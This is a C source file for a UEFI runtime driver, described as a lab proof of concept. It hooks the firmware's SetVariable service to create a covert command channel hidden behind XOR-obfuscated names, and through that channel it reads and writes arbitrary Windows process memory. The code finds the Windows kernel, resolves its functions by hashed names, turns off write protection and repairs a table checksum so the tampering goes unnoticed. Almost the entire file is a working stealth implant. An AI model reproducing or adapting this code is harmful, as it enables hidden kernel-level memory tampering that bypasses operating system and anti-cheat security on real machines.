/*
 * Minimal UEFI runtime driver (lab POC).
 *
 * - Hooks EFI_RUNTIME_SERVICES.SetVariable only (GetVariable stays firmware).
 * - Commands: PING, READ_PROC / WRITE_PROC (MmCopyVirtualMemory).
 * - Wire: 72 bytes per command; 1..8 commands per SetVariable (batch).
 * - Windows side: NtSetSystemEnvironmentValueEx + Profile.h channel (see GenerateProfile.py).
 */
#define ZEROEFI_EFI 1
#include "protocol.h"
#include "efi_min.h"

void *memcpy(void *dst, const void *src, UINTN n)
{
    UINT8 *d = (UINT8 *)dst;
    const UINT8 *s = (const UINT8 *)src;
    while (n--) {
        *d++ = *s++;
    }
    return dst;
}

void *memset(void *dst, int c, UINTN n)
{
    UINT8 *d = (UINT8 *)dst;
    while (n--) {
        *d++ = (UINT8)c;
    }
    return dst;
}

static const UINT8 gNameEnc[] = ZEFI_PROFILE_NAME_XOR;
static const UINT8 gGuidEnc[] = ZEFI_PROFILE_GUID_XOR;
static UINT8 gVarNameBytes[ZEFI_PROFILE_NAME_LEN];
static CHAR16 *gVarName = (CHAR16 *)gVarNameBytes;
static UINT8 gVendorGuidBytes[16];
static UINT64 gCmdTag;

static EFI_BOOT_SERVICES    *gBS;
static EFI_RUNTIME_SERVICES *gRT;

static EFI_SET_VARIABLE gOrigSetVariable;
static EFI_EVENT        gEvExit;
static EFI_EVENT        gEvVirt;
static volatile UINT8     gRuntime;
static volatile UINT8     gVirtual;

static EFI_GUID gDummyProtoGuid = { 0x7c9e2d41, 0x5b83, 0x4a67,
                                    { 0xb2, 0x1d, 0x9e, 0x44, 0x60, 0x7a, 0x8c, 0x35 } };
static EFI_GUID gExitGuid = EFI_EVENT_EXIT_BOOT_SERVICES_GUID_INIT;
static EFI_GUID gVirtGuid = EFI_EVENT_VIRTUAL_ADDRESS_CHANGE_GUID_INIT;
static UINT64   gDummyProtocolData;

static void InitProfile(void)
{
    UINTN i;
    const volatile UINT8 *ne = gNameEnc;
    const volatile UINT8 *ge = gGuidEnc;
    volatile UINT8 nkey = (UINT8)ZEFI_PROFILE_NAME_KEY;
    volatile UINT8 nstep = (UINT8)ZEFI_PROFILE_NAME_STEP;
    volatile UINT8 gkey = (UINT8)ZEFI_PROFILE_GUID_KEY;
    volatile UINT8 gstep = (UINT8)ZEFI_PROFILE_GUID_STEP;

    for (i = 0; i < sizeof(gNameEnc); i++) {
        gVarNameBytes[i] = (UINT8)(ne[i] ^
            (UINT8)(nkey + (UINT8)(i * nstep)));
    }
    gVarNameBytes[sizeof(gNameEnc) - 1] = 0;
    gVarNameBytes[sizeof(gNameEnc) - 2] = 0;
    for (i = 0; i < 16; i++) {
        gVendorGuidBytes[i] = (UINT8)(ge[i] ^
            (UINT8)(gkey + (UINT8)(i * gstep)));
    }
    gCmdTag = ZEFI_PROFILE_TAG_MASKED ^ ZEFI_PROFILE_TAG_KEY;
}

static BOOLEAN GuidEqual(const EFI_GUID *a, const UINT8 *b)
{
    const UINT8 *x = (const UINT8 *)a;
    UINTN i;
    for (i = 0; i < 16; i++) {
        if (x[i] != b[i]) {
            return FALSE;
        }
    }
    return TRUE;
}

static BOOLEAN StrEqual16(const CHAR16 *a, const CHAR16 *b)
{
    if (a == NULL || b == NULL) {
        return FALSE;
    }
    while (*a != 0 && *b != 0) {
        if (*a != *b) {
            return FALSE;
        }
        a++;
        b++;
    }
    return *a == *b;
}

static UINT32 ReadCr0(void)
{
    UINT64 v;
    __asm__ __volatile__("mov %%cr0, %0" : "=r"(v));
    return (UINT32)v;
}

static void WriteCr0(UINT32 v)
{
    UINT64 x = (UINT64)v;
    __asm__ __volatile__("mov %0, %%cr0" : : "r"(x) : "memory");
}

static UINT64 ReadRflags(void)
{
    UINT64 v;
    __asm__ __volatile__("pushfq; popq %0" : "=r"(v));
    return v;
}

static void WriteRflags(UINT64 v)
{
    __asm__ __volatile__("pushq %0; popfq" : : "r"(v) : "memory", "cc");
}

static UINT64 ReadMsr(UINT32 msr)
{
    UINT32 lo, hi;
    __asm__ __volatile__("rdmsr" : "=a"(lo), "=d"(hi) : "c"(msr));
    return ((UINT64)hi << 32) | lo;
}

#define H_IoGetCurrentProcess        0xE921EFA903D5D6A1ULL
#define H_PsLookupProcessByProcessId 0x8A9495B5004B3E52ULL
#define H_MmCopyVirtualMemory        0xBDFCA8C431BAF4B6ULL
#define H_ObfDereferenceObject       0xB61941B7EB2F33E5ULL

typedef struct {
    UINT64 Base;
    void  *(EFIAPI *FnCurrentProcess)(void);
    INT32  (EFIAPI *FnPsLookup)(void *ProcessId, void **Process);
    INT32  (EFIAPI *FnMmCopyVirtualMemory)(void *SourceProcess, void *SourceAddress,
                                           void *TargetProcess, void *TargetAddress,
                                           UINTN BufferSize, UINT32 PreviousMode,
                                           UINTN *ReturnSize);
    void   (EFIAPI *FnDeref)(void *Object);
} KernelApis;

static KernelApis gKernel;
static UINT8      gKernelReady;
static UINT8      gKernelInitFailed;

static UINT64 Fnv1a64(const char *s)
{
    UINT64 h = 0xCBF29CE484222325ULL;
    while (*s) {
        h ^= (UINT8)*s++;
        h *= 0x100000001B3ULL;
    }
    return h;
}

static UINT64 FindNtoskrnlBase(void)
{
    UINT64 lstar = ReadMsr(0xC0000082u);
    UINT64 p;
    UINT32 i;

    if (lstar < 0xFFFF800000000000ULL) {
        return 0;
    }
    p = lstar & ~0xFFFULL;
    for (i = 0; i < 0x8000u; i++) {
        const UINT8 *mz = (const UINT8 *)p;
        if (mz[0] == 'M' && mz[1] == 'Z') {
            UINT32 e_lfanew = *(const UINT32 *)(mz + 0x3C);
            if (e_lfanew < 0x1000) {
                const UINT8 *nt = mz + e_lfanew;
                if (nt[0] == 'P' && nt[1] == 'E' && nt[2] == 0 && nt[3] == 0) {
                    UINT16 machine = *(const UINT16 *)(nt + 4);
                    UINT16 magic = *(const UINT16 *)(nt + 24);
                    if (machine == 0x8664 && magic == 0x20B) {
                        return p;
                    }
                }
            }
        }
        if (p < 0x1000) {
            break;
        }
        p -= 0x1000;
    }
    return 0;
}

static UINT64 KernelExportByHash(UINT64 base, UINT64 want_hash)
{
    const UINT8 *mz = (const UINT8 *)base;
    UINT32 e_lfanew = *(const UINT32 *)(mz + 0x3C);
    const UINT8 *nt = mz + e_lfanew;
    UINT32 exp_rva = *(const UINT32 *)(nt + 24 + 0x70);
    UINT32 exp_size = *(const UINT32 *)(nt + 24 + 0x74);
    const UINT8 *exp;
    UINT32 num_names, i;
    const UINT32 *names;
    const UINT16 *ords;
    const UINT32 *funcs;

    if (exp_rva == 0 || exp_size == 0) {
        return 0;
    }
    exp = mz + exp_rva;
    num_names = *(const UINT32 *)(exp + 24);
    funcs = (const UINT32 *)(mz + *(const UINT32 *)(exp + 28));
    names = (const UINT32 *)(mz + *(const UINT32 *)(exp + 32));
    ords = (const UINT16 *)(mz + *(const UINT32 *)(exp + 36));

    for (i = 0; i < num_names; i++) {
        const char *cur = (const char *)(mz + names[i]);
        if (Fnv1a64(cur) == want_hash) {
            UINT16 ord = ords[i];
            UINT32 rva = funcs[ord];
            if (rva >= exp_rva && rva < exp_rva + exp_size) {
                return 0;
            }
            return base + rva;
        }
    }
    return 0;
}

static void EnsureKernelApis(void)
{
    UINT64 base;

    if (gKernelReady || gKernelInitFailed) {
        return;
    }
    base = FindNtoskrnlBase();
    if (base == 0) {
        gKernelInitFailed = 1;
        return;
    }
    gKernel.Base = base;
    gKernel.FnCurrentProcess = (void *)KernelExportByHash(base, H_IoGetCurrentProcess);
    gKernel.FnPsLookup = (void *)KernelExportByHash(base, H_PsLookupProcessByProcessId);
    gKernel.FnMmCopyVirtualMemory = (void *)KernelExportByHash(base, H_MmCopyVirtualMemory);
    gKernel.FnDeref = (void *)KernelExportByHash(base, H_ObfDereferenceObject);
    if (gKernel.FnPsLookup != 0 && gKernel.FnMmCopyVirtualMemory != 0 &&
        gKernel.FnCurrentProcess != 0) {
        gKernelReady = 1;
    }
}

static void ExecuteCommand(ZEROEFI_CMD *cmd)
{
    UINT32 op = cmd->Command;

    if (cmd->Tag != gCmdTag) {
        cmd->Status = 0xC000000Du;
        return;
    }
    cmd->Status = 0;
    cmd->Result = 0;
    EnsureKernelApis();

    if (op == ZEROEFI_CMD_PING) {
        UINT32 flags = 0;
        if (gRuntime) {
            flags |= ZEROEFI_FLAG_RUNTIME;
        }
        if (gVirtual) {
            flags |= ZEROEFI_FLAG_VIRTUAL;
        }
        if (gKernel.Base != 0) {
            flags |= ZEROEFI_FLAG_KERNEL;
        }
        if (gKernelReady) {
            flags |= ZEROEFI_FLAG_APIS;
        }
        cmd->Extra[0] = gKernel.Base;
        cmd->Result = (UINT64)flags;
        return;
    }

    if (cmd->Size == 0 || cmd->Size > (64ULL * 1024 * 1024)) {
        cmd->Status = 0xC000000Du;
        return;
    }
    if (op != ZEROEFI_CMD_READ_PROC && op != ZEROEFI_CMD_WRITE_PROC) {
        cmd->Status = 0xC0000002u;
        return;
    }
    if (!gKernelReady) {
        cmd->Status = 0xC0000002u;
        return;
    }

    {
        void *proc = NULL;
        void *cur = gKernel.FnCurrentProcess();
        UINTN done = 0;
        UINT32 ntstatus = (UINT32)gKernel.FnPsLookup(
            (void *)(UINTN)cmd->ProcessId, &proc);
        if (ntstatus != 0) {
            cmd->Status = ntstatus;
            return;
        }
        if (op == ZEROEFI_CMD_READ_PROC) {
            ntstatus = (UINT32)gKernel.FnMmCopyVirtualMemory(
                proc, (void *)(UINTN)cmd->Address,
                cur, (void *)(UINTN)cmd->Buffer,
                (UINTN)cmd->Size, 0, &done);
        } else {
            ntstatus = (UINT32)gKernel.FnMmCopyVirtualMemory(
                cur, (void *)(UINTN)cmd->Buffer,
                proc, (void *)(UINTN)cmd->Address,
                (UINTN)cmd->Size, 0, &done);
        }
        if (gKernel.FnDeref != 0) {
            gKernel.FnDeref(proc);
        }
        cmd->Status = ntstatus;
        cmd->Result = done;
    }
}

static EFI_STATUS EFIAPI HookSetVariable(CHAR16 *VariableName, EFI_GUID *VendorGuid,
                                         UINT32 Attributes, UINTN DataSize, void *Data)
{
    (void)Attributes;

    if (gRuntime && gVirtual && VariableName != NULL && VendorGuid != NULL) {
        if (GuidEqual(VendorGuid, gVendorGuidBytes) &&
            StrEqual16(VariableName, gVarName)) {
            if (DataSize == 0 && Data == NULL) {
                return EFI_SUCCESS;
            }
            if (Data != NULL && DataSize >= ZEROEFI_WIRE_HDR_SIZE &&
                (DataSize % ZEROEFI_WIRE_HDR_SIZE) == 0 &&
                DataSize <= ZEROEFI_BATCH_MAX) {
                UINT8 key[8] = ZEFI_PROFILE_WIRE_XOR;
                UINTN slots = DataSize / ZEROEFI_WIRE_HDR_SIZE;
                UINTN i;

                zefi_wire_xform_batch((unsigned char *)Data, (unsigned int)DataSize, key);
                for (i = 0; i < slots; i++) {
                    ZEROEFI_CMD *slot = (ZEROEFI_CMD *)((UINT8 *)Data +
                        i * ZEROEFI_WIRE_HDR_SIZE);
                    if (slot->Tag == gCmdTag) {
                        ExecuteCommand(slot);
                    }
                }
                zefi_wire_xform_batch((unsigned char *)Data, (unsigned int)DataSize, key);
                return EFI_SUCCESS;
            }
            return EFI_SUCCESS;
        }
    }

    if (gOrigSetVariable != NULL) {
        return gOrigSetVariable(VariableName, VendorGuid, Attributes, DataSize, Data);
    }
    return EFI_UNSUPPORTED;
}

static void EFIAPI OnExitBootServices(EFI_EVENT Event, void *Context)
{
    (void)Context;
    if (gBS != NULL) {
        gBS->CloseEvent(Event);
    }
    gRuntime = 1;
}

static void EFIAPI OnVirtualAddressChange(EFI_EVENT Event, void *Context)
{
    EFI_RUNTIME_SERVICES *rt = gRT;
    (void)Event;
    (void)Context;

    if (rt != NULL) {
        if (gOrigSetVariable != NULL) {
            rt->ConvertPointer(0, (void **)&gOrigSetVariable);
        }
        rt->ConvertPointer(0, (void **)&gRT);
    }
    gVirtual = 1;
}

static void InstallHooks(void)
{
    UINTN tpl;
    UINT64 flags = 0;
    UINT32 cr0 = 0;
    BOOLEAN wp_changed = FALSE;

    tpl = gBS->RaiseTPL(TPL_HIGH_LEVEL);
    cr0 = ReadCr0();
    if ((cr0 & 0x00010000u) != 0) {
        flags = ReadRflags();
        __asm__ __volatile__("cli" : : : "memory");
        WriteCr0((UINT32)(cr0 & ~0x00010000u));
        wp_changed = TRUE;
    }

    gOrigSetVariable = gRT->SetVariable;
    gRT->SetVariable = HookSetVariable;

    if (wp_changed) {
        WriteCr0(cr0);
        WriteRflags(flags);
    }

    gRT->Hdr.CRC32 = 0;
    gBS->CalculateCrc32((void *)&gRT->Hdr, gRT->Hdr.HeaderSize, &gRT->Hdr.CRC32);
    gBS->RestoreTPL(tpl);
}

EFI_STATUS EFIAPI SysCfgEntry(EFI_HANDLE ImageHandle, EFI_SYSTEM_TABLE *SystemTable)
{
    EFI_STATUS status;

    gBS = SystemTable->BootServices;
    gRT = SystemTable->RuntimeServices;
    InitProfile();

    status = gBS->InstallProtocolInterface(&ImageHandle, &gDummyProtoGuid,
                                           EFI_NATIVE_INTERFACE, &gDummyProtocolData);
    if (EFI_ERROR(status)) {
        return status;
    }

    status = gBS->CreateEventEx(EVT_NOTIFY_SIGNAL, TPL_NOTIFY, OnExitBootServices,
                                NULL, &gExitGuid, &gEvExit);
    if (EFI_ERROR(status)) {
        return status;
    }

    status = gBS->CreateEventEx(EVT_NOTIFY_SIGNAL, TPL_NOTIFY, OnVirtualAddressChange,
                                NULL, &gVirtGuid, &gEvVirt);
    if (EFI_ERROR(status)) {
        return status;
    }

    InstallHooks();
    return EFI_SUCCESS;
}